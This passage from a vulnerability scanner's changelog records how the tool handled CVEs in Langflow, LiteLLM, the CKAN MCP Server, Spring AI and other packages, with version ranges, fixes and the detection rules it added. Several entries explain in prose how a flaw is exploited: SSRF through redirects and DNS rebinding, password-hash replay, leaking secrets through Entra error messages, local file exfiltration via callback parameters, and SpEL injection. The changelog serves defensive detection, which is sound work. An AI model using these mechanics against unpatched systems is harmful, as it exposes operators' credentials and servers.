| CVE-2026-120038 | 6.5 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-120038-001` (MEDIUM): 1.0.0 up to 1.13.0, IBM's range; the server's OpenAI key sent to a caller's `base_url`; fixed in 1.13.1 (c6acf282, read at the tags, matched by wording) and backported to 1.12.9. A stated version required. Not an MCP surface. | not filed |
| CVE-2026-120083 | 5.4 | `langflow` (PyPI) | **On the new pin** `AAK-LANGFLOW-CVE-2026-120038-001` (MEDIUM): a request forgery, not traced to a commit; fixed in 1.13.1. | not filed |
| CVE-2026-128866 | 6.5 | `langflow` (PyPI) | **On the new pin** `AAK-LANGFLOW-CVE-2026-120038-001` (MEDIUM): a request forgery, not traced to a commit; fixed in 1.13.1. | not filed |
| CVE-2026-128878 | 6.4 | `langflow` (PyPI) | **On the new pin** `AAK-LANGFLOW-CVE-2026-120038-001` (MEDIUM): a request forgery, not traced to a commit; fixed in 1.13.1. | not filed |
| CVE-2026-120078 | 7.5 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-120078-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range; the administrator-only policy on stored workflows, not traced (4ca41fcd is the closest change); fixed in 1.13.1. A stated version required. Not an MCP surface. | #1354 |
| CVE-2026-127061 | 6.5 | `langflow` (PyPI) | **On the new pin** `AAK-LANGFLOW-CVE-2026-120078-001` (HIGH): broken object-level authorization, not traced to a commit; fixed in 1.13.1. | not filed |
| CVE-2026-120071 | 5.4 | `langflow` (PyPI) | **On the new pin** `AAK-LANGFLOW-CVE-2026-120078-001` (HIGH): improper access control, not traced to a commit; fixed in 1.13.1. | not filed |
| CVE-2026-120077 | 4.2 | `langflow` (PyPI) | **On the new pin** `AAK-LANGFLOW-CVE-2026-120078-001` (HIGH): improper access control, not traced to a commit; fixed in 1.13.1. | not filed |

CVSS is IBM's CVSS 3.1 score in NVD's record (its Primary metric for CVE-2026-115549, its Secondary
one for the rest) and the score IBM's bulletin states.

## 2026-12-07 (v0.7.0): #1348 to #1352, two CKAN MCP Server records, two LiteLLM records left to the advisory feed and a kernel record out of scope, 1 new rule

The watcher filed the five on 6 Dec. Each is read here on 2026-12-07 against NVD's API record and
the vendor's advisory, and against what ships: the CKAN MCP Server's npm tarballs and the vendor's
log inside them, LiteLLM's source at its release tags, and OSV's records. NVD's records are saved
unedited under tests/fixtures/nvd_cna, and OSV's current record of GHSA-69x8-hrgq-fjj8 under
tests/fixtures/cves/cve-2026-145676-litellm/osv. One CKAN record joins the CKAN rule of 2026-12-04,
the other gets a new pin, the two LiteLLM records stay in the advisory feed with no floor moved, and
the kernel record has nothing a pin reads. Each claim is measured in
tests/test_cve_batch_2026_12_07.py, except what the bundled feed reports, which the LiteLLM sections
say was measured outside the suite.

### CVE-2026-76811 (#1351): joined to the CKAN rule of 2026-12-04

**`AAK-MCP-CKAN-CVE-2026-76812-001` now carries CVE-2026-76811: npm `@aborruso/ckan-mcp-server`
from 0.4.66 below 0.4.112, at the rule's CRITICAL.** GHSA-38f8-m897-jm7w, the vendor's advisory for
`@aborruso/ckan-mcp-server` below 0.4.110: `querySparqlEndpoint` guarded `fetch` with one check of
the endpoint's first host, so a redirect reached an internal address unchecked; the check resolved
the name apart from the lookup `fetch` makes, so a name rebound after it passed; and a lookup that
failed let the request through. The tool returned what it fetched (CVSS 3.1 7.5, AC:H, CWE-918,
CWE-350, CWE-441). It is the request path GHSA-vmrr-v4xp-42cx (CVE-2026-76812) reaches over the
unauthenticated HTTP transport, and the vendor's log fixes both in v0.4.110 with one `safeFetch`
that checks every hop.

Read in the npm tarballs, as on 2026-12-04: 0.4.65 has no `sparql_query`; 0.4.66 adds it with no
host check; at 0.4.108 `assertHostnameResolvesSafe` returns when the lookup throws; 0.4.112 sends
the tool's fetches through `safeFetch`. npm and the git tags still have no 0.4.109 to 0.4.111, and
`latest` is 0.4.147. The advisory also names the Cloudflare Workers branch of `makeCkanRequest`,
which it says cannot reach internal addresses, and the MQA metrics fetch, whose host,
data.europa.eu, is a constant in the code; neither is a path a caller can point at an internal
host, so the rule's range stands. A second rule would report one dependency twice for one fix, so
the record joins the CRITICAL rule, as lower-band records sharing a fix joined the flyto-core and
codebase-memory-mcp rules on 2026-11-26, and it is reported at CRITICAL; the rule's limitation
says so.

### CVE-2026-76813 (#1352): new pin 2026-12-07

**The CKAN MCP Server gets `AAK-MCP-CKAN-CVE-2026-76813-001`: npm `@aborruso/ckan-mcp-server`
below 0.4.112, HIGH.** GHSA-q5gv-wppg-53fv: `makeCkanRequest`, which every tool's request to a
portal goes through, read the whole response into memory with no size limit and decompressed it in
one synchronous `gunzipSync`, `brotliDecompressSync` or `inflateSync` call with no limit on the
output, so a portal the caller named, or one a redirect reached, could answer with a compression
bomb that exhausted the server's memory or blocked its event loop for every client (CVSS 3.1 7.5,
CWE-400, CWE-409, CWE-770). The record and the advisory give below 0.4.111 and no lower bound.

Read in the npm tarballs: 0.3.1 to 0.4.30 call axios with no `maxContentLength`; 0.4.31 asks for
the raw bytes and decodes them with the synchronous calls, uncapped; 0.4.108 still sets no limit;
0.4.112 caps the response at 32 MiB (`maxContentLength`, `maxBodyLength`, and a byte count on the
fetch branch) and the decompressed output at 64 MiB (`maxOutputLength`), both overridable by
environment variables. The vendor's log puts this fix in v0.4.111, which npm never got, so the floor
is 0.4.112, and the row takes the advisory's range: every release below it, those before 0.4.31
included. `latest` is 0.4.147, so a version must be stated.

`AAK-MCP-CKAN-CVE-2026-73846-001` already reports every release below 0.4.112, and two of its flaws,
the cache-key collision and the MQA host check, were fixed in the same vendor release, but it is
MEDIUM; raising it would report those flaws at HIGH, so this record gets its own rule, as
CVE-2026-76812 did on 2026-12-04. The record names the GitHub project alone and OSV has no record of
the advisory, so `aak update` adds nothing for it. PyPI's `ckan-mcp-server` is still ondics' 0.0.1.

### CVE-2026-145676 (#1348): left to the advisory feed, no pin

**LiteLLM's password-hash replay gets no pin; `AAK-KNOWN-VULN-001` reports it as
GHSA-69x8-hrgq-fjj8.** VulnCheck's record of GHSA-69x8-hrgq-fjj8: the proxy
stored user passwords as unsalted SHA-256 hashes, returned them from `/user/info`, `/user/update`
and `/spend/users` to any authenticated user, and `/v2/login` accepted the stored hash as the
password, so one user logged in as another (CVSS 3.1 8.1, CWE-836). The record names
`pkg:pypi/litellm` below 1.83.0; GitHub's reviewed advisory, published in April with no CVE id,
gives the same.

Read at the tags: `proxy/auth/login_utils.py` at v1.82.6-nightly compares the submitted password
with the stored value both as given and hashed, so the stored hash itself logs in; at
v1.83.0-nightly it calls `verify_password` (scrypt) and re-hashes a legacy SHA-256 value on login.
The lower end is the advisory's and was not read.

It is the proxy's UI login, with no MCP path, as the LiteLLM records of 2026-11-11, 2026-11-26 and
2026-12-06 were, so no pin names it. OSV's PyPI record of GHSA-69x8-hrgq-fjj8 now lists the CVE as
an alias, so `aak update` keeps that record and drops NVD's entry as its twin. Measured on the feed
`aak update` would write: `AAK-KNOWN-VULN-001` reports a uv.lock on 1.60.0 and 1.82.6 at HIGH as
GHSA-69x8-hrgq-fjj8, with the CVE in the evidence, and not on 1.83.0 or 1.112.2 (`latest`). The feed
bundled with this build, rebuilt on 2026-12-06, already holds the record and gives the same answers,
measured outside the test suite, which reads a frozen copy of an older feed. Every release below
1.83.0 also fires `AAK-MCP-LITELLM-CVE-2026-59822-001`, for another flaw.

### CVE-2026-145671 (#1350, filed as a stale floor): left to the advisory feed, no floor moves

**LiteLLM's Entra ID credential parameters get no pin, and `AAK-MCP-LITELLM-CVE-2026-136535-001`
keeps its 1.104.0 floor.** VulnCheck's record of GHSA-2rwg-2wh4-7c4f, an advisory in BerriAI/litellm
that GitHub's global database does not hold: the proxy's request-body blocklist left out the Azure
Entra ID credential parameters, so an authenticated user with access to an Azure model set
`client_id` to an environment-variable reference in a chat completion or image request and read
secrets such as the master key back from Entra's error messages (CVSS 3.1 7.7, CWE-184). The record
names `pkg:pypi/litellm` on four lines: below 1.106.9, 1.108.0 below 1.108.6, 1.109.0 below 1.109.1,
and from the first release below 1.110.0-rc.2.

Read at the tags: `proxy/auth/auth_utils.py` adds `_AZURE_ENTRA_CREDENTIAL_PARAMS` (`tenant_id`,
`client_id`, `client_secret`, `azure_username`, `azure_password`, `azure_scope`) to the blocklist at
v1.106.9, v1.106.12, v1.108.6, v1.109.1, v1.110.0-rc.2, v1.110.0 and v1.112.2, and not at v1.106.8,
v1.107.0-rc.4, v1.108.0, v1.108.5, v1.109.0 or v1.110.0-rc.1. The four fixes hold at each tag read.

The watcher titled it `pin floor stale` against the CVE-2026-136535 rule, which reports the stdio
MCP flaw up to 1.104.0. This flaw is in the proxy's request checks, with no MCP path, as the
blocklist gap of GHSA-g5ff-637f-6q2m was on 2026-12-06, so a floor raise would report later releases
under the stdio flaw, and no new rule names it. OSV holds no PyPI record of the advisory, only a
git-range import of the CVE, so `aak update` keeps NVD's entry, and the feed bundled with this build
already carries it, with the same answers (measured outside the suite). Measured on the feed `aak
update` would write: `AAK-KNOWN-VULN-001` reports a uv.lock on 1.60.0, 1.106.8, 1.108.5 and 1.109.0
at HIGH, and not on 1.110.0 or 1.112.2 (`latest`). The record's fourth line
starts at the first release, so the feed reports the fixed releases of the older lines too:
1.106.9, 1.108.6 and 1.109.1 are reported, measured. A record whose fourth line started at 1.110.0
would narrow it; PyPI has no 1.110.0 pre-release, so 1.110.0 is that line's first release. From
1.104.0 up no pin fires on these releases, and the feed reports them alone.

### CVE-2026-139219 (#1349): out of scope

**The Linux kernel's socket-buffer reference count, an unrelated match.** The kernel CNA's record:
`__skb_clone()` raised `dataref` without bound while `skb_cloned()` read only its low 16 bits, so
about 32,770 `AF_PACKET` sockets let an unprivileged user in a user and network namespace free a
buffer's head while clones still pointed at it (CVSS 3.1 7.8). Its description passed the watcher's
relevance check only on the credit line, which names Anthropic. No MCP or agent software is
involved, and nothing AAK reads states a kernel version.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-76811 | 7.5 | `@aborruso/ckan-mcp-server` (npm) | The same pin as CVE-2026-76812, `AAK-MCP-CKAN-CVE-2026-76812-001` (CRITICAL): 0.4.66, where `sparql_query` arrives, up to 0.4.108, read in the tarballs; the advisory's fix, 0.4.110, was never published, so the floor is 0.4.112. Reported at the rule's CRITICAL. A stated version required. | #1351 |
| CVE-2026-76813 | 7.5 | `@aborruso/ckan-mcp-server` (npm) | **New pin** `AAK-MCP-CKAN-CVE-2026-76813-001` (HIGH): every release up to 0.4.108, read in the tarballs; the advisory's fix, 0.4.111, was never published, so the floor is 0.4.112. A stated version required. | #1352 |
| CVE-2026-145676 | 8.1 | `litellm` (PyPI) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports below 1.83.0 at HIGH as GHSA-69x8-hrgq-fjj8, after `aak update` and from the feed bundled with this build, measured. No pin. | #1348 |
| CVE-2026-145671 | 7.7 | `litellm` (PyPI) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports below 1.110.0 at HIGH from NVD's entry, after `aak update` and from the feed bundled with this build, measured; the record's fourth line makes it report the fixed 1.106.9, 1.108.6 and 1.109.1 lines too. No pin; the CVE-2026-136535 floor stays at 1.104.0. | #1350 |
| CVE-2026-139219 | 7.8 | Linux kernel (`skb` reference count) | **Out of scope**, non-pinnable: an unrelated match on Anthropic in the credit line; nothing AAK reads states a kernel version. | #1349 |

CVSS is the CNA's CVSS 3.1 score in NVD's record: VulnCheck's for the LiteLLM records, GitHub's for
the CKAN records and the kernel CNA's for CVE-2026-139219.

## 2026-12-07 (v0.7.0): Maven in the advisory feed, LangChain4j's #1340 record and ArcadeDB's records, no new rule

Notes for item 63 of the completeness build, which gave the advisory feed Maven: `aak update`
reads OSV's Maven export, `nvd_feed` maps a `pkg:maven` packageURL, and `AAK-KNOWN-VULN-001` reads
pom.xml, Gradle build files and version catalogs. Two dispositions said a Maven coordinate was not
read, LangChain4j's on 2026-12-06 and ArcadeDB's on 2026-08-03, 2026-08-19 and 2026-11-26. Their
rows stay as written. This section says what the feed reports now, measured on the feed `aak update`
would write from NVD's records, saved unedited under tests/fixtures/nvd_cna, in
tests/test_cve_batch_2026_12_07_maven.py. No rule changes.

### CVE-2026-145153 (#1340): advisory feed 2026-12-07

**LangChain4j's embedding-store filter injection is reported by `AAK-KNOWN-VULN-001` after `aak
update`, HIGH. No pin.** VulnCheck's record names `dev.langchain4j:langchain4j-pgvector` and the
`-mariadb`, `-milvus`, `-milvus-v2`, `-mongodb-atlas` and `-chroma` modules by packageURL, with four
ranges per module (two for `-milvus-v2`, from 1.19.0-beta29), and the feed now takes them. OSV holds no Maven record of GHSA-6wgf-c23j-fj2v
(queried by package and version on 2026-12-07), so the entry comes from NVD's record and lasts while
that record is inside the 120 days of changes `aak update` reads (it was last modified on
2026-12-04). Measured: a pom.xml on `langchain4j-pgvector` 1.5.3-beta10 and `langchain4j-chroma`
1.23.0-beta32 fires once per module at HIGH, a build.gradle line on 1.11.11-beta19 fires, and
1.5.4-beta11, 1.11.12-beta19 and 1.23.0-beta33 do not. A version `langchain4j-bom` sets is not
judged, so a project that declares the stores with no version and takes it from that BOM is not
reported. No pin is added: `jvm_mcp_sdk_pins` reads the first three numbers of a version, so it
cannot tell 1.23.0-beta32, which the record lists as affected, from 1.23.0-beta33, the fix, and the
feed reads Maven's own order and does, measured. The LangChain.js Redis and MongoDB stores got pins
in October, before the feed held NVD's records; a pin here would report the record without `aak
update`, which is the owner's call. The bundled feed holds no Maven entry; its lane admits the
`dev.langchain4j` modules, so the next bundled-feed refresh carries the record while NVD's window
holds it.

### CVE-2026-134324, CVE-2026-134327, CVE-2026-134329, CVE-2026-134337, CVE-2026-67357, CVE-2026-68578 and CVE-2026-75845: ArcadeDB on Maven

**The four records of 2026-11-21 now also reach `AAK-KNOWN-VULN-001` on Maven; the three earlier ones
still map to nothing.** The image pins of 2026-11-26 (`AAK-MCP-ARCADEDB-CVE-2026-134327-001`,
`AAK-MCP-ARCADEDB-CVE-2026-134337-001`) keep their rows and their ranges, read in the source and the
jars. NVD's records name `com.arcadedb` modules by packageURL: CVE-2026-134324 `arcadedb-gremlin` and
`arcadedb-mcp`, CVE-2026-134327 `arcadedb-engine`, `arcadedb-grpcw`, `arcadedb-ha-raft` and
`arcadedb-postgresw`, CVE-2026-134329 `arcadedb-mcp`, CVE-2026-134337 `arcadedb-native`. After `aak
update` the feed reports a pom.xml on `arcadedb-mcp`, `arcadedb-engine` and `arcadedb-native` 26.10.2
at the record's levels (MEDIUM, and HIGH for `arcadedb-native`), measured, and nothing on 26.11.1. The
ranges are the record's and were not checked against the jars: CVE-2026-134327 starts
`arcadedb-grpcw`, `-ha-raft` and `-postgresw` at 0, though ArcadeDB's MCP code arrived in 26.3.1.
CVE-2026-67357, CVE-2026-68578 and CVE-2026-75845 name only the vendor and product (`ArcadeData`,
`arcadedb`), with no packageURL and no row in `data/cna_package_map.json`, and OSV has no Maven
record of `com.arcadedb:arcadedb-server` at 26.7.2, so nothing reports them; their rows still say
out of scope. A reviewed package-map row would bring them in, but `arcadedb-mcp` is on Maven Central
only from 26.8.1, and the 2026-11-26 section found the MCP code inside `arcadedb-server` at 26.3.1,
so which module such a row names is a disposition of its own, not a note.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-145153 | 8.1 | LangChain4j (`dev.langchain4j:langchain4j-pgvector` and five more modules, Maven) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports a stated version in the record's ranges, four per module and two for `-milvus-v2` (below 1.5.4-beta11, 1.11.12-beta19, 1.19.4-beta29 and 1.23.0-beta33 on their lines) at HIGH, from NVD's packageURLs, measured; a version `langchain4j-bom` sets is not judged. No pin. | #1340 |

CVSS is the CNA's CVSS 3.1 score in NVD's record.

## 2026-12-07 (v0.7.0): CVE-2026-22738, Spring AI's SimpleVectorStore, 1 new rule

The follow-up #89 left for the next disposition batch. NVD published CVE-2026-22738 on 2026-03-27
and the watcher never filed it: it reads NVD's MCP keyword feed and the packages the pin tables
name, and no pin named a Spring AI package. #89 shipped `AAK-SPRING-AI-FILTER-EXPR-001` for the
code shape the record describes, a rule that does not read the version; this section adds the
version pin. Read on 2026-12-07 against NVD's API record, GitHub's GHSA-fvh3-672c-7p6c as OSV
serves it, Maven Central's version list and Spring AI's source at the release tags. NVD's record is
saved unedited under tests/fixtures/nvd_cna, and OSV's records under
tests/fixtures/cves/cve-2026-22738-spring-ai/osv. Each claim is measured in
tests/test_cve_2026_22738_spring_ai.py.

### CVE-2026-22738 (not filed): new pin 2026-12-07

**Spring AI gets `AAK-SPRINGAI-CVE-2026-22738-001`: Maven `org.springframework.ai:spring-ai-vector-store`
from 1.0.0 below 1.0.5 and from 1.1.0 below 1.1.4, CRITICAL.** VMware's record: `SimpleVectorStore`
has a SpEL injection when a user-supplied value is used as a filter expression key, so an attacker
can run code, and only applications that use `SimpleVectorStore` and pass user input as a filter
key are affected (CVSS 3.1 9.8, CWE-917), from 1.0.0 before 1.0.5 and from 1.1.0 before 1.1.4.
GHSA-fvh3-672c-7p6c names one package, `spring-ai-vector-store`, from 1.0.0 and, on the 1.1 line,
from 1.1.0-M1.

Read at the tags: `SimpleVectorStore` turns the filter into a SpEL string and evaluates it with
`SpelExpressionParser` and a `StandardEvaluationContext` at v1.0.0-M7, v1.0.0-M8, v1.0.0-RC1,
v1.0.0, v1.0.4, v1.1.0-M1, v1.1.0-RC1, v1.1.0 and v1.1.3, and through
`SimpleVectorStoreFilterExpressionEvaluator`, which runs no SpEL, at v1.0.5 and v1.1.4. The SpEL
converter is the same file at v1.0.4 and v1.0.5; the fix is in the store. 1.0.0-M7 is the module's
first release on Maven Central, and the 1.0.0 milestones read as 1.0.0 and are reported: the
record's range leaves them out, and their source has the flaw. v2.0.0-M1 to -M3 still evaluate SpEL
and v2.0.0-M4 does not; no record names a 2.0 milestone and they read as 2.0.0, so they are not
reported, a stated limitation.

The pin reads `spring-ai-vector-store` and, for a declaration with no version, the `spring-ai-bom`
in the same file, which is how Spring AI's docs set the version. `spring-ai-advisors-vector-store`,
`spring-ai-rag` and the vector-store modules depend on the module, and a project that names only
those is not reported; nor is a version set the way Spring Initializr writes it for Gradle
(`set('springAiVersion', ...)`). A limitations fixture records both. The pin reads the version, not
whether the application uses `SimpleVectorStore` or passes user input as a key, and
`AAK-SPRING-AI-FILTER-EXPR-001` reports the code shape. `SimpleVectorStore` is no MCP surface, so
the rule carries no MCP id.

OSV's Maven export holds GHSA-fvh3-672c-7p6c, so after `aak update` `AAK-KNOWN-VULN-001` reports a
stated version at CRITICAL and stands down on the line the pin reports, measured on a pom.xml on
1.0.3. The feed does not judge a version a BOM sets, so the pin alone reports the fixture that
takes its version from `spring-ai-bom`. The bundled feed holds no Maven entry; with the package in
a pin table, the lane admits it at the next bundled-feed refresh. OSV also holds
GHSA-qc4j-qjqx-vr58 (CVE-2026-40967), a filter-expression converter injection in the same module,
fixed in 1.0.6 and 1.1.5. No rule names it; after `aak update` the feed reports it at HIGH beside
the pin, measured, and the remediation names both fixes.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-22738 | 9.8 | `org.springframework.ai:spring-ai-vector-store` (Maven) | **New pin** `AAK-SPRINGAI-CVE-2026-22738-001` (CRITICAL): 1.0.0 up to 1.0.4 and 1.1.0 up to 1.1.3, read at the tags; fixed in 1.0.5 and 1.1.4. A version stated in the file, or set there by `spring-ai-bom`, required. `AAK-SPRING-AI-FILTER-EXPR-001` (#89) reports the code shape. Not an MCP surface. | not filed |

CVSS is the CNA's CVSS 3.1 score in NVD's record.

## 2026-12-06 (v0.7.0): #1338 to #1342, a Langflow record of IBM's bulletin, two LiteLLM records left to the advisory feed and two out of scope, 1 new rule

The watcher filed the five on 6 Dec. Each is read here on 2026-12-06 against NVD's API record,
its CVE record and the vendor's bulletin or advisory, and against what ships: Langflow's and
LiteLLM's source at their release tags, Filestash's commits, tags and Docker Hub images, and
LangChain4j's advisory. NVD's records are saved unedited under tests/fixtures/nvd_cna, and OSV's
current record of GHSA-g5ff-637f-6q2m under tests/fixtures/cves/cve-2026-145673-litellm/osv. One
record gets a new pin, two stay in the advisory feed with no floor moved, and two have nothing a
pin reads. Each claim is measured in tests/test_cve_batch_2026_12_06.py.

### CVE-2026-120068 (#1341): new pin 2026-12-06

**Langflow gets `AAK-LANGFLOW-CVE-2026-120068-001`: PyPI `langflow` from 1.0.0 below 1.13.1,
HIGH.** IBM's record: a missing authorization check in the public flow build functionality let
an unauthenticated attacker run code on the server (CVSS 3.1 8.1, AC:H, CWE-862). It is one more
record of IBM's bulletin 7297616, fetched again on 2026-12-06 and unchanged since 20 Nov, with the
bulletin's range, 1.0.0 through 1.13.0, fixed in 1.13.1, so it gets a rule of its own, as the
twelve records of 2026-12-03 to 2026-12-05 did. GitHub's GHSA-8gmp-6939-qjw7 is unreviewed and
names no package, and OSV has no record of it.

Not traced to a commit. The public build is `POST /api/v1/build_public_tmp/{flow_id}/flow`, in
`api/v1/chat.py`, and that file is the same at the v1.13.0 and v1.13.1 tags; no subject of the 34
commits between them names the public build. v1.13.0 is the first tag where the public build runs
its graph under a principal that resolves no user connection (`FAMILY_LEGACY_PUBLIC_CHAT`), and the
bulletin says some of its issues were first fixed before 1.13.1, but IBM ties no record to those
releases, so the rule takes IBM's range. No v1 route at 1.2.0 (`chat.py`, `endpoints.py`,
`flows.py`) mentions a public flow, and `build_public_tmp` is in `chat.py` from 1.3.0; the releases
below 1.3.0 are reported under IBM's range, which the limitation says. IBM names no MCP surface, so
the rule carries no MCP id. `latest` is 1.13.5, so a version must be stated. After `aak update` the
record reaches `AAK-KNOWN-VULN-001` through the package map's Langflow OSS row, which stands down
on the line the rule reports, measured.

### CVE-2026-145672 (#1338): left to the advisory feed, no floor moves

**LiteLLM's callback file read gets no pin, and `AAK-MCP-LITELLM-CVE-2026-136535-001` keeps its
1.104.0 floor.** VulnCheck's record of GHSA-w4c7-34wj-hqm8, an advisory in BerriAI/litellm that
GitHub's global database does not hold: on a proxy with an Enterprise license, a request to any
LLM route could set callback parameters such as `gcs_path_service_account`, and the proxy read
that local file and sent it to a URL the caller chose, so an unauthenticated caller took the
process environment, master key included (CVSS 3.1 10.0, CWE-73). The record names
`pkg:pypi/litellm` below 1.103.10, 1.104.0 below 1.104.8, 1.105.0 below 1.105.6 and 1.106.0 below
1.106.5; the advisory says a proxy with no license does not load the code.

Read at the tags: `integrations/gcs_bucket/gcs_bucket_base.py` takes the service-account path from
the request's `standard_callback_dynamic_params` at v1.60.0, v1.103.9, v1.104.0, v1.104.7,
v1.105.5 and v1.106.4, and only from the logger's own configuration at v1.103.10, v1.104.8,
v1.105.6, v1.106.5 and v1.112.1 (b3287e39, LiteLLM PR 48602, on the 1.103 line). The record's
range holds at each end that was read.

The watcher titled it `pin floor stale` against the CVE-2026-136535 rule, because no pin reports
1.104.0 to 1.106.4. That rule reports the stdio MCP command flaw up to 1.104.0, the release that
turned stdio servers off by default. This flaw is in the proxy's logging callbacks, with no MCP
path, as the LiteLLM records of 2026-11-11 and 2026-11-26 were, so a floor raise would report later
releases under the stdio flaw, and no new rule names it. The packageURL maps the record to PyPI,
and OSV holds no PyPI record of the advisory, only a git-range import of the CVE, so `aak update`
keeps NVD's entry. Measured on the feed `aak update` would write from the saved records:
`AAK-KNOWN-VULN-001` reports a uv.lock on 1.60.0, 1.103.9, 1.104.0, 1.104.7, 1.105.5 and 1.106.4
at CRITICAL, and not on 1.103.10, 1.104.8, 1.105.6, 1.106.5 or 1.112.2 (`latest`). From 1.104.0 to
1.106.4 no pin fires and the feed reports it alone. The bundled feed does not hold it, so without
`aak update` it is not reported, and no scan sees whether a proxy has an Enterprise license. The
watcher still finds 1.104.0 and later unreported by any pin, and this section names the record, so
it does not file it again.

### CVE-2026-145673 (#1342): the CVE id of GHSA-g5ff-637f-6q2m, in the advisory feed since 2026-11-11

**No pin; `AAK-KNOWN-VULN-001` reports it after `aak update`, as GHSA-g5ff-637f-6q2m.** VulnCheck's
record cites GitHub's GHSA-g5ff-637f-6q2m, which the 2026-11-11 section left to the advisory feed
(#1129) before it had a CVE id: an authenticated caller passed Vertex AI credentials in
`request_body` to `/utils/transform_request`, whose request-body blocklist left out
`vertex_ai_credentials`, so a Google external-account credential made the proxy read a local file
and send it to a token URL the caller chose (CVSS 3.1 8.1, CWE-20). OSV's record of the advisory
now lists the CVE as an alias. It is the proxy's request handling, with no MCP path, so the
2026-11-11 reasoning stands and no floor moves.

The record names fixes on seven lines, below 1.88.6 and, for 1.89.x to 1.94.x, below 1.89.7,
1.90.7, 1.91.5, 1.92.2, 1.93.2 and 1.94.3; the advisory names below 1.95.0. Read at the tags:
`vertex_ai_credentials` is in the blocklist of `proxy/auth/auth_utils.py` at v1.88.6, v1.89.7,
v1.94.3 and v1.95.0, and not at v1.84.0, v1.85.0, v1.88.5, v1.89.6 or v1.94.2, so the backports
the record names are real. `aak update` keeps OSV's ranges and drops NVD's entry for the same CVE,
so the feed still reports the backport releases: measured, a uv.lock on 1.60.0, 1.88.5, 1.88.6,
1.94.2 and 1.94.3 is reported at HIGH as GHSA-g5ff-637f-6q2m with CVE-2026-145673 in the evidence,
and 1.95.0 is not. An OSV record that names the backports would narrow it. Every release below
1.95.0 already fires a LiteLLM pin for another flaw, so a scan without `aak update` still reports
those releases, under those rules.

### CVE-2026-142275 (#1339) and CVE-2026-145153 (#1340): out of scope

**Filestash (CVE-2026-142275, #1339).** VulnCheck's record: the MCP OAuth flow sent its
authorization code to any `redirect_uri`, so a logged-in user who followed a crafted
`/mcp/authorize` link handed an attacker a code to exchange at `/mcp/token` for the user's session
token (CVSS 3.1 8.1, CWE-601). The range is a git range, from 7821bc86 ("feature (mcp): mcp
server", 1 Apr 2025) up to a6347229 (25 Nov 2026), which parses the URI, takes only http and
https, and shows a consent page naming the host before it redirects. The handler is Filestash's
own, compiled in by `server/plugin/index.go`. What keeps it out is that nothing a project names
states a version. Filestash ships from its GitHub repository and as the image `machines/filestash`.
A repository pin judges a release tag, and the newest tag, v0.4 (2019), predates the handler; the
record's packageURL is `pkg:github/mickael-kerjean/filestash`, which `nvd_feed` does not map.
Docker Hub's tags state no version: `latest` was rebuilt on 2026-12-06, after the fix reached
`master`; `lowa` (2025-07-18) and `latest-amd64` (2025-06-30) were built inside the range and have
not moved since; `trial` (2025-02-28) and the commit tags, the newest from June 2023, predate the
handler. A versioned release or image tag would make it a pin.

**LangChain4j (CVE-2026-145153, #1340).** VulnCheck's record of GHSA-6wgf-c23j-fj2v: the pgvector,
MariaDB, Milvus, MongoDB Atlas and Chroma embedding stores wrote metadata filter values that are
not strings into the query with `toString()` and no escaping, so loosely typed values from request
JSON or a model's tool output could rewrite a search or a `removeAll` (CVSS 3.1 8.1, CWE-89 and
CWE-943), fixed on four lines in 1.5.4-beta11, 1.11.12-beta19, 1.19.4-beta29 and 1.23.0-beta33.
Every package the record and the advisory name is a Maven coordinate:
`dev.langchain4j:langchain4j-pgvector` and the `-mariadb`, `-milvus`, `-milvus-v2`,
`-mongodb-atlas` and `-chroma` modules. `jvm_mcp_sdk_pins` reads Maven and Gradle manifests for MCP
SDK coordinates alone, the advisory feed reads PyPI, npm, crates.io and Go, and `nvd_feed` drops a
`pkg:maven` packageURL, so nothing AAK reads states one of these versions. It is the boundary
CVE-2026-55405, an earlier filter flaw in two of these stores, met on 2026-07-13. A pin table for
JVM coordinates outside the MCP SDKs would reopen it.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-120068 | 8.1 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-120068-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range; not traced to a commit, and no v1 route mentions a public flow before 1.3.0. A stated version required. Not an MCP surface. | #1341 |
| CVE-2026-145672 | 10.0 | `litellm` (PyPI) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 1.103.10, 1.104.0 below 1.104.8, 1.105.0 below 1.105.6 and 1.106.0 below 1.106.5, at CRITICAL, measured. No pin; the CVE-2026-136535 floor stays at 1.104.0. | #1338 |
| CVE-2026-145673 | 8.1 | `litellm` (PyPI) | **Advisory feed, after `aak update`**: reported as GHSA-g5ff-637f-6q2m (in the feed since 2026-11-11, #1129), below 1.95.0, at HIGH, measured; the backport releases the record names as fixed are reported too, since OSV's ranges win. No pin. | #1342 |
| CVE-2026-142275 | 8.1 | Filestash (GitHub repository, image `machines/filestash`) | **Out of scope**, non-pinnable: no release tag or image tag states a version inside the range. Fixed on `master` by a6347229. | #1339 |
| CVE-2026-145153 | 8.1 | LangChain4j (`dev.langchain4j:langchain4j-pgvector` and five more modules, Maven) | **Out of scope**, non-pinnable: Maven coordinates outside the MCP SDKs are not read. Fixed in 1.5.4-beta11, 1.11.12-beta19, 1.19.4-beta29 and 1.23.0-beta33. | #1340 |

CVSS is the CNA's CVSS 3.1 score in NVD's record.

## 2026-12-05 (v0.6.39): #1319 to #1324, six Langflow records of IBM's bulletin, 6 new rules

The watcher filed #1319 to #1321 on 4 Dec and #1322 to #1324 on 5 Dec. Each is read here on
2026-12-05 against NVD's API record, its CVE record, IBM's bulletin 7297616 (fetched again,
unchanged since 20 Nov) and Langflow's source at its release tags, its pull requests and its PyPI
releases. NVD's records are saved unedited under tests/fixtures/nvd_cna; GitHub's advisories for
the six are unreviewed and name no package, and OSV has none. All six are HIGH (CVSS 3.1 8.8) and
IBM's range is the same for each, Langflow OSS 1.0.0 through 1.13.0, fixed in 1.13.1, so each gets
a rule of its own on PyPI `langflow` from 1.0.0 below 1.13.1, as the six records of 2026-12-03
